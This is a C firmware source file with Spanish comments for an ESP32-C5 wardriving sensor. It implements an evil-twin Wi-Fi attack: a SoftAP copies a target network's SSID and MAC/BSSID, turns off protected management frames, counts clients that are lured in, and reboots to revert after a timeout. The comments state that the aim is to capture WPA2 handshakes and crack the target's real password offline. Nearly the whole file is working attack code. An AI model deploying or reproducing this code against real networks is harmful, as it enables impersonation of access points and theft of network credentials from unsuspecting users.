/*
 * evil_twin — SoftAP señuelo con el SSID/BSSID de un AP objetivo (opt-in).
 *
 * Implementación real solo si CONFIG_WARDRIVE_EVIL_TWIN_ENABLE=y; si no, stub
 * inerte. Ver la cabecera para el diseño, las limitaciones y el aviso legal.
 */

#include "evil_twin.h"

#if CONFIG_WARDRIVE_EVIL_TWIN_ENABLE

#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"
#include "freertos/task.h"

#include "wifi_mgr.h"

static const char *TAG = "EVIL_TWIN";

static QueueHandle_t s_queue = NULL;

/* Reversión: timer + bandera + task propio (ver cb_reversion/tarea_reversion). */
static esp_timer_handle_t s_timer_rev = NULL;
static volatile bool s_revertir_pendiente = false;

static void revertir(void);
static void tarea_reversion(void *pv);
static twin_status_t s_status;
static twin_request_t s_req;
static TickType_t s_deadline = 0;

/* Guardamos la config STA para restaurarla al revertir: al pasar a APSTA el
 * driver puede reescribirla, y sin ella el sensor no vuelve al hotspot. */
static wifi_config_t s_sta_cfg_bak;
static bool s_have_bak = false;


bool twin_enqueue(const twin_request_t *req)
{
    if (s_queue == NULL || req == NULL || req->channel < 1) {
        return false;
    }
    return xQueueSend(s_queue, req, 0) == pdTRUE;
}

bool twin_is_active(void)
{
    return s_status.active;
}

void twin_get_status(twin_status_t *out)
{
    if (out == NULL) {
        return;
    }
    *out = s_status;
    if (s_status.active) {
        TickType_t ahora = xTaskGetTickCount();
        uint32_t ms = (s_deadline > ahora) ? (uint32_t)((s_deadline - ahora) * portTICK_PERIOD_MS) : 0;
        out->remaining_s = (uint16_t)(ms / 1000);
        /* Contar clientes asociados al SoftAP señuelo. */
        wifi_sta_list_t lista = {0};
        if (esp_wifi_ap_get_sta_list(&lista) == ESP_OK) {
            out->clients = (uint32_t)lista.num;
        }
    } else {
        out->remaining_s = 0;
        out->clients = 0;
    }
}

static void revertir(void)
{
    if (!s_status.active) {
        return; /* idempotente: la llama el timer Y el task de escaneo */
    }

    /* REVERSIÓN POR REINICIO (decisión de diseño, no pereza).
     *
     * Volver en caliente de WIFI_MODE_APSTA no es fiable en el C5: probado en
     * hardware, tras el cambio de modo el driver deja el escaneo bloqueado
     * dentro de esp_wifi_scan_start() y la STA no reasocia, así que el sensor
     * se queda sin red, sin canal de control y sin volver a barrer. El blob es
     * cerrado y no hay documentación de ese caso.
     *
     * El reinicio devuelve SIEMPRE el sensor a un estado limpio conocido:
     * arranca, asocia al hotspot, obtiene IP y reanuda el escaneo. Cuesta ~5 s
     * y el sensor es desatendido, así que es un precio irrelevante comparado
     * con quedarse inutilizado en mitad de un engagement.
     */
    ESP_LOGW(TAG, "Señuelo terminado: reiniciando el sensor para volver a un "
             "estado limpio (volver de APSTA en caliente no es fiable en C5)");
    s_status.active = false;
    vTaskDelay(pdMS_TO_TICKS(300)); /* que salga el log por UART */
    esp_restart();
}

/*
 * Reversión por TIMER, no por el task de escaneo.
 *
 * Por qué: al pasar a WIFI_MODE_APSTA la radio queda en el canal del señuelo y
 * `esp_wifi_scan_start()` deja de completar, así que el task de escaneo se
 * bloquea y `twin_service()` no vuelve a ejecutarse. Si el temporizador viviera
 * ahí, el señuelo NUNCA se apagaría: el sensor se quedaría sin red, sin canal de
 * control y clavado en el canal suplantado. El esp_timer corre en su propia
 * tarea, así que revierte aunque el scanner esté atascado.
 */
/*
 * La reversión NO se ejecuta en el callback del timer: esp_wifi_stop()/start()
 * y esp_wifi_connect() son llamadas pesadas y no deben correr en el contexto de
 * la tarea de esp_timer (bloquea a todos los demás timers del sistema).
 * El callback solo levanta una bandera; el trabajo lo hace un task propio.
 */
static void cb_reversion(void *arg)
{
    (void)arg;
    ESP_LOGW(TAG, "Timeout del señuelo: marcando reversión");
    s_revertir_pendiente = true;
}

static void tarea_reversion(void *pv)
{
    (void)pv;
    for (;;) {
        if (s_revertir_pendiente) {
            s_revertir_pendiente = false;
            revertir();
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }
}

static bool levantar_ap(const twin_request_t *req)
{
    /* Backup de la config STA antes de tocar el modo. */
    if (esp_wifi_get_config(WIFI_IF_STA, &s_sta_cfg_bak) == ESP_OK) {
        s_have_bak = true;
    } else {
        s_have_bak = false;
        ESP_LOGW(TAG, "No se pudo respaldar la config STA");
    }

    /* 0) La netif del AP tiene que existir ANTES de APSTA. El proyecto solo crea
     *    la de STA (esp_netif_create_default_wifi_sta en wifi_mgr.c), así que al
     *    pasar a APSTA el driver escribía sobre una netif nula y moría con
     *    "Load access fault". Se crea una sola vez. */
    static bool s_netif_ap_ok = false;
    if (!s_netif_ap_ok) {
        if (esp_netif_create_default_wifi_ap() == NULL) {
            ESP_LOGE(TAG, "No se pudo crear la netif del AP");
            s_status.last_err = ESP_FAIL;
            return false;
        }
        s_netif_ap_ok = true;
        ESP_LOGI(TAG, "netif del AP creada");
    }

    /* 1) APSTA PRIMERO: la interfaz AP solo existe en un modo que la incluya.
     *    Ponerlo después de set_mac devuelve ESP_ERR_WIFI_MODE (0x3005), que es
     *    lo que pasaba antes.
     *    Efecto lateral: durante esta ventana la radio salta al canal del
     *    señuelo y la STA pierde el enlace, así que el canal de control UDP deja
     *    de responder unos segundos. Es inevitable si se quiere suplantar BSSID. */
    esp_err_t e = esp_wifi_set_mode(WIFI_MODE_APSTA);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "set_mode(APSTA): %s", esp_err_to_name(e));
        s_status.last_err = (int32_t)e;
        return false;
    }

    /* La interfaz AP acaba de habilitarse y no está levantada: aquí sí se puede
     * fijar su MAC (requisito del driver). Debe diferir de la de la STA. */
    esp_err_t err_mac = esp_wifi_set_mac(WIFI_IF_AP, req->bssid);
    if (err_mac != ESP_OK) {
        ESP_LOGE(TAG, "No se pudo fijar la MAC del SoftAP (BSSID %02X:%02X:%02X:%02X:%02X:%02X): %s",
                 req->bssid[0], req->bssid[1], req->bssid[2],
                 req->bssid[3], req->bssid[4], req->bssid[5],
                 esp_err_to_name(err_mac));
        s_status.last_err = (int32_t)err_mac;
        esp_wifi_set_mode(WIFI_MODE_STA);
        return false;
    }

    /* APSTA mantiene la STA conectada al hotspot, así que el canal UDP sigue
     * vivo durante toda la sesión: se puede consultar twin_status. */
    wifi_config_t ap_cfg = {0};
    size_t slen = strnlen(req->ssid, sizeof(ap_cfg.ap.ssid));
    memcpy(ap_cfg.ap.ssid, req->ssid, slen);
    ap_cfg.ap.ssid_len = (uint8_t)slen;
    /* Clave del señuelo: es NUESTRA, no la del objetivo. El handshake se captura
     * igual y luego se crackea la PSK real offline contra el .pcap. */
    strlcpy((char *)ap_cfg.ap.password, CONFIG_WARDRIVE_TWIN_PSK,
            sizeof(ap_cfg.ap.password));
    ap_cfg.ap.channel = req->channel;
    ap_cfg.ap.max_connection = CONFIG_WARDRIVE_TWIN_MAX_CLIENTS;
    ap_cfg.ap.authmode = WIFI_AUTH_WPA2_PSK;
    ap_cfg.ap.pmf_cfg.required = false;

    e = esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "set_config(AP): %s", esp_err_to_name(e));
        s_status.last_err = (int32_t)e;
        revertir();
        return false;
    }

    ESP_LOGW(TAG, "Señuelo ACTIVO: SSID='%s' BSSID=%02X:%02X:%02X:%02X:%02X:%02X ch=%u (%u s)",
             req->ssid,
             req->bssid[0], req->bssid[1], req->bssid[2],
             req->bssid[3], req->bssid[4], req->bssid[5],
             (unsigned)req->channel, (unsigned)req->duration_s);

    s_status.active = true;
    s_status.last_err = 0;
    s_deadline = xTaskGetTickCount() + pdMS_TO_TICKS(req->duration_s * 1000u);

    /* Timer de seguridad: revierte aunque el task de escaneo esté bloqueado. */
    if (s_timer_rev == NULL) {
        const esp_timer_create_args_t args = {
            .callback = cb_reversion,
            .name = "twin_rev",
        };
        if (esp_timer_create(&args, &s_timer_rev) != ESP_OK) {
            ESP_LOGE(TAG, "No se pudo crear el timer de reversión");
            s_timer_rev = NULL;
        }
    }
    if (s_timer_rev != NULL) {
        esp_timer_stop(s_timer_rev); /* por si quedó armado */
        esp_timer_start_once(s_timer_rev, (uint64_t)req->duration_s * 1000000ULL);
    }
    return true;
}

void twin_service(void)
{
    if (s_queue == NULL) {
        return;
    }

    /* 1) Arrancar si hay petición nueva (solo si no hay sesión activa). */
    twin_request_t req;
    if (xQueueReceive(s_queue, &req, 0) == pdTRUE) {
        if (s_status.active) {
            ESP_LOGW(TAG, "Señuelo ya activo: petición descartada");
        } else {
            uint16_t dur = req.duration_s;
            if (dur == 0 || dur > CONFIG_WARDRIVE_TWIN_TIMEOUT_S) {
                dur = CONFIG_WARDRIVE_TWIN_TIMEOUT_S;
            }
            req.duration_s = dur;
            s_req = req;
            levantar_ap(&s_req);
        }
    }

    /* 2) Revertir al expirar. Esto NO es opcional: sin ello el STA se queda
     *    fuera del hotspot y el canal UDP muere para siempre. */
    if (s_status.active && xTaskGetTickCount() >= s_deadline) {
        revertir();
    }
}


void evil_twin_init(void)
{
    memset(&s_status, 0, sizeof(s_status));
    s_queue = xQueueCreate(2, sizeof(twin_request_t));
    if (s_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola del senuelo");
        return;
    }
    /* Task propio para la reversión: NO puede hacerse desde el callback del
     * esp_timer (bloquearía el resto de timers) ni desde el scanner (que se
     * bloquea dentro de esp_wifi_scan_start en modo APSTA). */
    if (xTaskCreate(tarea_reversion, "twin_rev", 4096, NULL, 3, NULL) != pdPASS) {
        ESP_LOGE(TAG, "Sin memoria para la tarea de reversión");
    }
}

#else /* !CONFIG_WARDRIVE_EVIL_TWIN_ENABLE: stubs inertes */

void evil_twin_init(void) {}
bool twin_enqueue(const twin_request_t *req) { (void)req; return false; }
bool twin_is_active(void) { return false; }
void twin_service(void) {}
void twin_get_status(twin_status_t *out)
{
    if (out != NULL) {
        out->active = false;
        out->clients = 0;
        out->remaining_s = 0;
        out->last_err = 0;
    }
}

#endif /* CONFIG_WARDRIVE_EVIL_TWIN_ENABLE */
